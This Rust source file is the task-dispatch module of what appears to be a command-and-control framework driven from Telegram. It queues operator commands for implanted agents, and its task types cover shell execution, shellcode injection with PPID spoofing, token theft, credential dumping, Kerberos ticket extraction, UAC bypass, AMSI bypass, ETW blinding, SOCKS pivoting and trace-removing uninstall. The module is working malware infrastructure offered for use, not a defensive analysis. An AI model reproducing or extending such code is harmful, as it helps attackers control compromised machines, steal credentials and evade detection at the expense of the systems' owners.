//! # Task Manager  The Job Dispatcher
//! 
//! When the operator types `/shell whoami` in Telegram, it doesn't instantly execute
//! on the target  it gets queued here as a "task" and waits for the agent's next
//! check-in to be dispatched. When the agent checks in, it picks up pending tasks,
//! executes them, and sends results back.
//! 
//! ## The Task Lifecycle
//! 
//! ```text
//!   OPERATOR                 TASK MANAGER              AGENT
//!   /shell dir       Queued (Pending)
//!                                                       Check-in
//!                           Dispatched  Executing...
//!                                                       Result
//!                           Completed   
//!   Result shown    
//! ```
//! 
//! ## Task Types
//! 
//! Tasks cover everything from basic shell commands to advanced operations:
//! - **Shell**: Execute system commands  
//! - **Upload/Download**: File transfers
//! - **DotNetExec**: Execute .NET assemblies in-memory
//! - **BofExec**: Execute BOF (Beacon Object Files)
//! - **ProcessInject**: Inject shellcode into remote processes
//! - **TokenSteal**: Steal security tokens from processes
//! - **Socks5Start/Stop**: Manage SOCKS proxies on agents
//! - **PortForward**: Set up port forwarding tunnels
//! - **Screenshot**: Capture target screen
//! - **ProcessList**: Enumerate running processes
//! - **Exit/Uninstall**: Agent lifecycle management
//! 
//! ## Priority System
//! 
//! Not all tasks are equal. An emergency kill or screenshot might need to jump
//! the queue. Tasks have priorities: Critical > High > Normal > Low.
//! Critical tasks (like Exit or Uninstall) always execute first.

use std::collections::{HashMap, VecDeque, BTreeMap};
use std::sync::Arc;
use tokio::sync::RwLock;
use chrono::{DateTime, Utc};
use serde::{Serialize, Deserialize};
use uuid::Uuid;
use log::{info, warn, debug, error};

// 
// TASK TYPES  EVERYTHING AN AGENT CAN DO
// 

/// All possible task types the operator can dispatch to an agent
#[derive(Debug, Clone, Serialize, Deserialize)]
pub enum TaskType {
    //  Basic Operations 
    /// Execute a shell command (cmd.exe / powershell / /bin/sh)
    Shell { command: String, use_powershell: bool },
    /// Get process list
    ProcessList,
    /// Capture a screenshot  
    Screenshot,
    /// Get system information refresh
    SystemInfo,
    
    //  File Operations 
    /// Upload a file to the agent
    Upload { local_path: String, remote_path: String },
    /// Download a file from the agent
    Download { remote_path: String },
    /// List directory contents
    ListDir { path: String },
    /// Read file contents
    ReadFile { path: String },
    
    //  .NET Execution Engine 
    /// Execute a .NET assembly in-memory (execute-assembly)
    DotNetExec {
        /// Raw assembly bytes (Base64 encoded for transport)
        assembly_bytes: Vec<u8>,
        /// Assembly name (for logging)
        assembly_name: String,
        /// Arguments to pass to Main() or specified method
        args: Vec<String>,
        /// Specific type/method to invoke (if None, invokes Main)
        entry_point: Option<String>,
        /// Whether to create separate AppDomain (isolation)
        use_appdomain: bool,
        /// Bypass AMSI before loading
        bypass_amsi: bool,
        /// Blind ETW before loading  
        blind_etw: bool,
    },
    
    //  BOF (Beacon Object File) Execution 
    /// Execute a COFF/BOF object in-process
    BofExec {
        /// Raw COFF object bytes
        object_bytes: Vec<u8>,
        /// BOF name (for logging)
        bof_name: String,
        /// Arguments to pass to the BOF entry point
        args: Vec<u8>,
        /// Whether to run asynchronously in background
        is_async: bool,
    },
    
    //  Process Injection 
    /// Inject shellcode into a remote process
    ProcessInject {
        /// Target PID  
        target_pid: u32,
        /// Shellcode to inject
        shellcode: Vec<u8>,
        /// Injection technique name
        technique: InjectionTechnique,
        /// Whether to start suspended (for early-bird)
        start_suspended: bool,
    },
    /// Spawn a new process and inject into it
    SpawnAndInject {
        /// Path to the process to spawn
        spawn_path: String,
        /// Shellcode to inject
        shellcode: Vec<u8>,
        /// Injection technique
        technique: InjectionTechnique,
        /// PPID to spoof
        spoof_ppid: Option<u32>,
    },
    
    //  Credential & Token Operations 
    /// Steal a token from a process  
    TokenSteal { target_pid: u32 },
    /// Revert to original token
    TokenRevert,
    /// Dump credentials (method varies by technique)
    CredentialDump { technique: String },
    /// Extract Kerberos tickets
    KerberosExtract,
    
    //  Network Operations 
    /// Start SOCKS5 proxy on the agent
    Socks5Start { bind_port: u16, auth: Option<(String, String)> },
    /// Stop SOCKS5 proxy
    Socks5Stop,
    /// Set up port forwarding
    PortForward { 
        local_port: u16, 
        remote_host: String, 
        remote_port: u16,
        direction: PortForwardDirection,
    },
    /// Stop port forwarding
    PortForwardStop { local_port: u16 },
    /// Enable pivot listener (for chaining agents)
    PivotStart { pivot_type: String, bind_port: u16 },
    /// Stop pivot listener
    PivotStop,
    
    //  Privilege Escalation 
    /// UAC bypass
    UacBypass { method: String },
    /// Named pipe impersonation 
    PipeElevate { pipe_name: Option<String> },
    
    //  Evasion & Configuration 
    /// Update sleep interval and jitter
    UpdateSleep { sleep_secs: u64, jitter_percent: u8 },
    /// Set kill date
    SetKillDate { date: DateTime<Utc> },
    /// Change transport protocol
    ChangeTransport { transport: String },
    
    //  Agent Lifecycle 
    /// Gracefully exit the agent process
    Exit,
    /// Exit and remove all traces (persistence, files, etc.)
    Uninstall,
    
    //  LOLBin Proxy Execution 
    /// Execute via MSBuild inline task
    MsBuildExec { payload: Vec<u8> },
    /// Execute via rundll32
    Rundll32Exec { dll_bytes: Vec<u8>, export: String },
}

impl std::fmt::Display for TaskType {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            TaskType::Shell { command, .. } => {
                let display = if command.len() > 40 {
                    let end = command.char_indices().nth(40).map(|(i,_)| i).unwrap_or(command.len());
                    format!("{}...", &command[..end])
                } else { command.clone() };
                write!(f, "Shell: {}", display)
            },
            TaskType::ProcessList => write!(f, "Process List"),
            TaskType::Screenshot => write!(f, "Screenshot"),
            TaskType::SystemInfo => write!(f, "System Info"),
            TaskType::Upload { remote_path, .. } => write!(f, "Upload  {}", remote_path),
            TaskType::Download { remote_path } => write!(f, "Download  {}", remote_path),
            TaskType::ListDir { path } => write!(f, "List Dir: {}", path),
            TaskType::ReadFile { path } => write!(f, "Read File: {}", path),
            TaskType::DotNetExec { assembly_name, .. } => write!(f, ".NET Exec: {}", assembly_name),
            TaskType::BofExec { bof_name, .. } => write!(f, "BOF Exec: {}", bof_name),
            TaskType::ProcessInject { target_pid, technique, .. } => 
                write!(f, "Inject  PID {} ({})", target_pid, technique),
            TaskType::SpawnAndInject { spawn_path, .. } => 
                write!(f, "Spawn+Inject: {}", spawn_path),
            TaskType::TokenSteal { target_pid } => write!(f, "Token Steal: PID {}", target_pid),
            TaskType::TokenRevert => write!(f, "Token Revert"),
            TaskType::CredentialDump { technique } => write!(f, "Cred Dump: {}", technique),
            TaskType::KerberosExtract => write!(f, "Kerberos Extract"),
            TaskType::Socks5Start { bind_port, .. } => write!(f, "SOCKS5 Start: :{}", bind_port),
            TaskType::Socks5Stop => write!(f, "SOCKS5 Stop"),
            TaskType::PortForward { local_port, remote_host, remote_port, .. } => 
                write!(f, "Port Fwd: :{}  {}:{}", local_port, remote_host, remote_port),
            TaskType::PortForwardStop { local_port } => write!(f, "Port Fwd Stop: :{}", local_port),
            TaskType::PivotStart { pivot_type, .. } => write!(f, "Pivot Start: {}", pivot_type),
            TaskType::PivotStop => write!(f, "Pivot Stop"),
            TaskType::UacBypass { method } => write!(f, "UAC Bypass: {}", method),
            TaskType::PipeElevate { .. } => write!(f, "Pipe Elevate"),
            TaskType::UpdateSleep { sleep_secs, jitter_percent } => 
                write!(f, "Sleep: {}s/{}%", sleep_secs, jitter_percent),
            TaskType::SetKillDate { date } => write!(f, "Kill Date: {}", date.format("%Y-%m-%d")),
            TaskType::ChangeTransport { transport } => write!(f, "Transport  {}", transport),
            TaskType::Exit => write!(f, "Exit"),
            TaskType::Uninstall => write!(f, "Uninstall"),
            TaskType::MsBuildExec { .. } => write!(f, "MSBuild Exec"),
            TaskType::Rundll32Exec { export, .. } => write!(f, "Rundll32: {}", export),
        }
    }
}

/// Injection technique selector
#[derive(Debug, Clone, Serialize, Deserialize)]
pub enum InjectionTechnique {
    EarlyBird,
    TpDirect,
    ModuleStomp,
    PhantomDll,
    RtlClone,
    FiberInject,
    Classic,
}

impl std::fmt::Display for InjectionTechnique {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            InjectionTechnique::EarlyBird => write!(f, "EarlyBird"),
            InjectionTechnique::TpDirect => write!(f, "TpDirect"),
            InjectionTechnique::ModuleStomp => write!(f, "ModuleStomp"),
            InjectionTechnique::PhantomDll => write!(f, "PhantomDLL"),
            InjectionTechnique::RtlClone => write!(f, "RtlClone"),
            InjectionTechnique::FiberInject => write!(f, "FiberInject"),
            InjectionTechnique::Classic => write!(f, "Classic"),
        }
    }
}

/// Port forward direction
#[derive(Debug, Clone, Serialize, Deserialize)]
pub enum PortForwardDirection {
    /// Agent listens, forwards to remote
    Local,
    /// Agent connects out, operator connects in
    Reverse,
}

// 
// TASK STATUS & PRIORITY
// 

/// Current status of a task in its lifecycle
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub enum TaskStatus {
    /// Queued, waiting for agent check-in
    Pending,
    /// Sent to agent, awaiting result
    Dispatched,
    /// Agent is actively executing this task
    Executing,
    /// Task completed successfully
    Completed,
    /// Task failed with error
    Failed,
    /// Task was cancelled by operator
    Cancelled,
    /// Task timed out waiting for result
    TimedOut,
}

impl std::fmt::Display for TaskStatus {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            TaskStatus::Pending => write!(f, " Pending"),
            TaskStatus::Dispatched => write!(f, " Dispatched"),
            TaskStatus::Executing => write!(f, " Executing"),
            TaskStatus::Completed => write!(f, " Completed"),
            TaskStatus::Failed => write!(f, " Failed"),
            TaskStatus::Cancelled => write!(f, " Cancelled"),
            TaskStatus::TimedOut => write!(f, " Timed Out"),
        }
    }
}

/// Task priority  higher priority tasks are dispatched first
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
pub enum TaskPriority {
    Low = 0,
    Normal = 1,
    High = 2,
    Critical = 3,
}

impl TaskPriority {
    /// Determine default priority for a task type
    pub fn default_for(task_type: &TaskType) -> Self {
        match task_type {
            // Lifecycle tasks are always critical
            TaskType::Exit | TaskType::Uninstall => TaskPriority::Critical,
            // Config changes are high priority (agent needs them ASAP)
            TaskType::UpdateSleep { .. } | TaskType::SetKillDate { .. } 
            | TaskType::ChangeTransport { .. } => TaskPriority::High,
            // Everything else is normal
            _ => TaskPriority::Normal,
        }
    }
}

// 
// TASK RESULT  WHAT COMES BACK FROM THE AGENT
// 

/// Result of a completed (or failed) task
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct TaskResult {
    /// The task ID this result belongs to
    pub task_id: String,
    /// Whether the task succeeded
    pub success: bool,
    /// Text output from the task (shell output, status messages, etc.)
    pub output: Option<String>,
    /// Binary data output (screenshots, downloaded files, etc.)
    pub data: Option<Vec<u8>>,
    /// Error message if the task failed
    pub error: Option<String>,
    /// When the result was received
    pub received_at: DateTime<Utc>,
    /// How long the task took to execute (ms)
    pub execution_time_ms: Option<u64>,
}

impl TaskResult {
    /// Create a successful text result
    pub fn success(task_id: &str, output: String) -> Self {
        Self {
            task_id: task_id.to_string(),
            success: true,
            output: Some(output),
            data: None,
            error: None,
            received_at: Utc::now(),
            execution_time_ms: None,
        }
    }

    /// Create a successful binary result (screenshot, file download)
    pub fn success_binary(task_id: &str, data: Vec<u8>) -> Self {
        Self {
            task_id: task_id.to_string(),
            success: true,
            output: None,
            data: Some(data),
            error: None,
            received_at: Utc::now(),
            execution_time_ms: None,
        }
    }
    
    /// Create a failure result
    pub fn failure(task_id: &str, error: String) -> Self {
        Self {
            task_id: task_id.to_string(),
            success: false,
            output: None,
            data: None,
            error: Some(error),
            received_at: Utc::now(),
            execution_time_ms: None,
        }
    }
    
    /// Format for Telegram notification
    pub fn to_telegram_message(&self) -> String {
        let status = if self.success { "" } else { "" };
        let duration = self.execution_time_ms
            .map(|ms| format!(" ({}ms)", ms))
            .unwrap_or_default();
        
        let mut msg = format!("{} Task [{}]{}\n", status, &self.task_id[..8.min(self.task_id.len())], duration);
        
        if let Some(ref output) = self.output {
            // Truncate long output for Telegram (4096 char limit)
            let truncated = if output.len() > 3500 {
                let end = output.char_indices().take_while(|&(i,_)| i < 3500).last().map(|(i,c)| i + c.len_utf8()).unwrap_or(output.len());
                format!("{}...\n\n[Truncated: {} bytes total]", &output[..end], output.len())
            } else {
                output.clone()
            };
            msg.push_str(&format!("\n```\n{}\n```", truncated));
        }
        
        if let Some(ref error) = self.error {
            msg.push_str(&format!("\n Error: {}", error));
        }
        
        if self.data.is_some() {
            msg.push_str("\n [Binary data attached]");
        }
        
        msg
    }
}

// 
// TASK  A SINGLE QUEUED OPERATION
// 

/// A task queued for execution on a specific agent
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Task {
    /// Unique task ID
    pub id: String,
    /// Short display ID (first 8 chars)
    pub short_id: String,
    /// Target agent ID
    pub agent_id: String,
    /// What to do
    pub task_type: TaskType,
    /// Priority level
    pub priority: TaskPriority,
    /// Current status
    pub status: TaskStatus,
    /// When the task was created
    pub created_at: DateTime<Utc>,
    /// When the task was dispatched to the agent
    pub dispatched_at: Option<DateTime<Utc>>,
    /// When the task completed (or failed)
    pub completed_at: Option<DateTime<Utc>>,
    /// The result (populated when agent responds)
    pub result: Option<TaskResult>,
    /// Who created this task (operator ID or "system")
    pub created_by: String,
    /// Optional timeout in seconds (task auto-fails if no result)
    pub timeout_secs: Option<u64>,
}

impl Task {
    /// Create a new pending task
    pub fn new(agent_id: &str, task_type: TaskType, created_by: &str) -> Self {
        let priority = TaskPriority::default_for(&task_type);
        let id = Uuid::new_v4().to_string();
        let short_id = id[..8.min(id.len())].to_string();
        
        Self {
            id,
            short_id,
            agent_id: agent_id.to_string(),
            task_type,
            priority,
            status: TaskStatus::Pending,
            created_at: Utc::now(),
            dispatched_at: None,
            completed_at: None,
            result: None,
            created_by: created_by.to_string(),
            timeout_secs: Some(300), // Default 5 min timeout
        }
    }
    
    /// Create a task with custom priority
    pub fn with_priority(mut self, priority: TaskPriority) -> Self {
        self.priority = priority;
        self
    }
    
    /// Create a task with custom timeout
    pub fn with_timeout(mut self, timeout_secs: u64) -> Self {
        self.timeout_secs = Some(timeout_secs);
        self
    }
    
    /// Mark task as dispatched
    pub fn mark_dispatched(&mut self) {
        self.status = TaskStatus::Dispatched;
        self.dispatched_at = Some(Utc::now());
    }
    
    /// Mark task as completed with result
    pub fn mark_completed(&mut self, result: TaskResult) {
        self.status = if result.success { TaskStatus::Completed } else { TaskStatus::Failed };
        self.completed_at = Some(Utc::now());
        self.result = Some(result);
    }
    
    /// Mark task as cancelled
    pub fn mark_cancelled(&mut self) {
        self.status = TaskStatus::Cancelled;
        self.completed_at = Some(Utc::now());
    }
    
    /// Check if the task has timed out
    pub fn is_timed_out(&self) -> bool {
        if let (Some(timeout), Some(dispatched)) = (self.timeout_secs, self.dispatched_at) {
            let elapsed = (Utc::now() - dispatched).num_seconds();
            elapsed > timeout as i64
        } else {
            false
        }
    }
    
    /// Pretty-print for Telegram
    pub fn to_telegram_line(&self) -> String {
        format!(
            "[{}] {} | {} | {} | Queued: {}",
            self.short_id,
            self.status,
            self.task_type,
            self.priority_emoji(),
            self.created_at.format("%H:%M:%S"),
        )
    }
    
    fn priority_emoji(&self) -> &str {
        match self.priority {
            TaskPriority::Critical => "",
            TaskPriority::High => "",
            TaskPriority::Normal => "",
            TaskPriority::Low => "",
        }
    }
}

// 
// TASK MANAGER  THE CENTRAL DISPATCHER
// 

/// The central task queue and dispatcher
/// 
/// Manages per-agent task queues, dispatches tasks during check-ins,
/// stores results, and handles timeouts.
/// 
/// Tasks are stored in priority-ordered queues per agent. When an agent
/// checks in, it gets all pending tasks (highest priority first).
pub struct TaskManager {
    /// Per-agent task queues: agent_id  priority-ordered queue
    queues: Arc<RwLock<HashMap<String, VecDeque<Task>>>>,
    /// All tasks ever created (for history/lookup): task_id  Task
    task_history: Arc<RwLock<HashMap<String, Task>>>,
    /// Pending result callbacks: task_id  one-shot sender
    /// (Used for synchronous task execution from Telegram)
    result_waiters: Arc<RwLock<HashMap<String, tokio::sync::oneshot::Sender<TaskResult>>>>,
    /// Maximum history size per agent before pruning
    max_history_per_agent: usize,
}

impl TaskManager {
    /// Create a new task manager
    pub fn new() -> Self {
        info!(" Task Manager initialized  ready to dispatch");
        Self {
            queues: Arc::new(RwLock::new(HashMap::new())),
            task_history: Arc::new(RwLock::new(HashMap::new())),
            result_waiters: Arc::new(RwLock::new(HashMap::new())),
            max_history_per_agent: 500,
        }
    }
    
    /// Queue a new task for an agent
    /// 
    /// Returns the task ID for tracking. The task will be dispatched
    /// on the agent's next check-in.
    pub async fn queue_task(&self, task: Task) -> String {
        let task_id = task.id.clone();
        let agent_id = task.agent_id.clone();
        
        info!(" Task queued: [{}] {}  agent {}", 
              task.short_id, task.task_type, &agent_id[..8.min(agent_id.len())]);
        
        // Add to agent's queue (in priority order)
        {
            let mut queues = self.queues.write().await;
            let queue = queues.entry(agent_id).or_default();
            
            // Insert in priority order (highest first)
            let insert_pos = queue.iter()
                .position(|t| t.priority < task.priority)
                .unwrap_or(queue.len());
            queue.insert(insert_pos, task.clone());
        }
        
        // Add to history
        {
            let mut history = self.task_history.write().await;
            history.insert(task_id.clone(), task);
        }
        
        task_id
    }
    
    /// Queue a task and wait for its result
    /// 
    /// This is the synchronous version  blocks until the agent executes
    /// the task and returns a result (or timeout). Used by Telegram bot
    /// commands that need to show output immediately.
    pub async fn queue_and_wait(
        &self, 
        task: Task, 
        timeout: std::time::Duration,
    ) -> Result<TaskResult, String> {
        let task_id = task.id.clone();
        
        // Create a one-shot channel for the result
        let (tx, rx) = tokio::sync::oneshot::channel();
        {
            let mut waiters = self.result_waiters.write().await;
            waiters.insert(task_id.clone(), tx);
        }
        
        // Queue the task
        self.queue_task(task).await;
        
        // Wait for result with timeout
        match tokio::time::timeout(timeout, rx).await {
            Ok(Ok(result)) => Ok(result),
            Ok(Err(_)) => Err("Result channel closed unexpectedly".to_string()),
            Err(_) => {
                // Cleanup waiter on timeout
                let mut waiters = self.result_waiters.write().await;
                waiters.remove(&task_id);
                Err(format!("Task [{}] timed out after {:?}", &task_id[..8.min(task_id.len())], timeout))
            }
        }
    }
    
    /// Get all pending tasks for an agent (called during check-in)
    /// 
    /// Returns tasks in priority order (Critical → High → Normal → Low).
    /// Marks all returned tasks as Dispatched.
    ///
    /// Lock ordering: queues lock is acquired and released BEFORE task_history
    /// lock to prevent deadlock with submit_result() which takes task_history first.
    pub async fn get_pending_tasks(&self, agent_id: &str) -> Vec<Task> {
        // Phase 1: Extract pending tasks from queue (hold queue lock briefly)
        let mut dispatched = Vec::new();
        {
            let mut queues = self.queues.write().await;
            if let Some(queue) = queues.get_mut(agent_id) {
                // Retain non-pending tasks in queue; extract only pending ones
                let mut kept = VecDeque::new();
                for task in queue.drain(..) {
                    if task.status == TaskStatus::Pending {
                        let mut t = task;
                        t.mark_dispatched();
                        dispatched.push(t);
                    } else {
                        kept.push_back(task);
                    }
                }
                *queue = kept;
            }
        } // ← queue lock dropped here

        // Phase 2: Batch-update history (separate lock scope, no deadlock risk)
        if !dispatched.is_empty() {
            let mut history = self.task_history.write().await;
            for task in &dispatched {
                history.insert(task.id.clone(), task.clone());
            }
            debug!(" Dispatching {} tasks to agent {}", 
                   dispatched.len(), &agent_id[..8.min(agent_id.len())]);
        }
        
        dispatched
    }
    
    /// Submit a result for a previously dispatched task
    pub async fn submit_result(&self, task_id: &str, result: TaskResult) {
        info!(" Result received for task [{}]: {}", 
              &task_id[..8.min(task_id.len())], if result.success { "success" } else { "failed" });
        
        // Update task in history
        {
            let mut history = self.task_history.write().await;
            if let Some(task) = history.get_mut(task_id) {
                task.mark_completed(result.clone());
            }
        }
        
        // Notify any waiter
        {
            let mut waiters = self.result_waiters.write().await;
            if let Some(sender) = waiters.remove(task_id) {
                let _ = sender.send(result);
            }
        }
    }
    
    /// Cancel a pending task
    pub async fn cancel_task(&self, task_id: &str) -> bool {
        let mut history = self.task_history.write().await;
        if let Some(task) = history.get_mut(task_id) {
            if task.status == TaskStatus::Pending {
                task.mark_cancelled();
                
                // Remove from agent's queue
                let agent_id = task.agent_id.clone();
                drop(history);
                
                let mut queues = self.queues.write().await;
                if let Some(queue) = queues.get_mut(&agent_id) {
                    queue.retain(|t| t.id != task_id);
                }
                
                info!(" Task [{}] cancelled", &task_id[..8.min(task_id.len())]);
                return true;
            }
        }
        false
    }
    
    /// Get task by ID
    pub async fn get_task(&self, task_id: &str) -> Option<Task> {
        let history = self.task_history.read().await;
        history.get(task_id).cloned()
    }
    
    /// Find task by short ID
    pub async fn find_by_short_id(&self, short_id: &str) -> Option<Task> {
        let history = self.task_history.read().await;
        history.values()
            .find(|t| t.id.starts_with(short_id) || t.short_id == short_id)
            .cloned()
    }
    
    /// Get pending task count for an agent
    pub async fn pending_count(&self, agent_id: &str) -> usize {
        let queues = self.queues.read().await;
        queues.get(agent_id)
            .map(|q| q.iter().filter(|t| t.status == TaskStatus::Pending).count())
            .unwrap_or(0)
    }
    
    /// Get recent task history for an agent (last N tasks)
    pub async fn recent_tasks(&self, agent_id: &str, limit: usize) -> Vec<Task> {
        let history = self.task_history.read().await;
        let mut tasks: Vec<_> = history.values()
            .filter(|t| t.agent_id == agent_id)
            .cloned()
            .collect();
        tasks.sort_by(|a, b| b.created_at.cmp(&a.created_at));
        tasks.truncate(limit);
        tasks
    }
    
    /// Check for timed-out tasks and mark them
    pub async fn check_timeouts(&self) {
        let mut history = self.task_history.write().await;
        let mut timed_out = Vec::new();
        
        for (id, task) in history.iter_mut() {
            if task.status == TaskStatus::Dispatched && task.is_timed_out() {
                task.status = TaskStatus::TimedOut;
                task.completed_at = Some(Utc::now());
                timed_out.push(id.clone());
            }
        }
        
        for id in &timed_out {
            warn!(" Task [{}] timed out", &id[..8.min(id.len())]);
        }
    }
    
    /// Format task listing for Telegram
    pub async fn to_telegram_listing(&self, agent_id: &str) -> String {
        let pending = self.pending_count(agent_id).await;
        let recent = self.recent_tasks(agent_id, 10).await;
        
        if recent.is_empty() {
            return format!(" No tasks for agent [{}]", &agent_id[..8.min(agent_id.len())]);
        }
        
        let mut output = format!(
            " Tasks for [{}] \n Pending: {}\n\n",
            &agent_id[..8.min(agent_id.len())], pending
        );
        
        for task in &recent {
            output.push_str(&format!("{}\n", task.to_telegram_line()));
        }
        
        output
    }
    
    /// Start background timeout checker
    pub async fn start_timeout_checker(self: Arc<Self>) {
        tokio::spawn(async move {
            loop {
                tokio::time::sleep(std::time::Duration::from_secs(30)).await;
                self.check_timeouts().await;
            }
        });
    }
}

// 
// GLOBAL SINGLETON
// 

use once_cell::sync::Lazy;

/// Global task manager instance
pub static GLOBAL_TASK_MANAGER: Lazy<Arc<TaskManager>> = Lazy::new(|| {
    Arc::new(TaskManager::new())
});

/// Convenience function to get the global task manager
pub fn task_manager() -> Arc<TaskManager> {
    GLOBAL_TASK_MANAGER.clone()
}
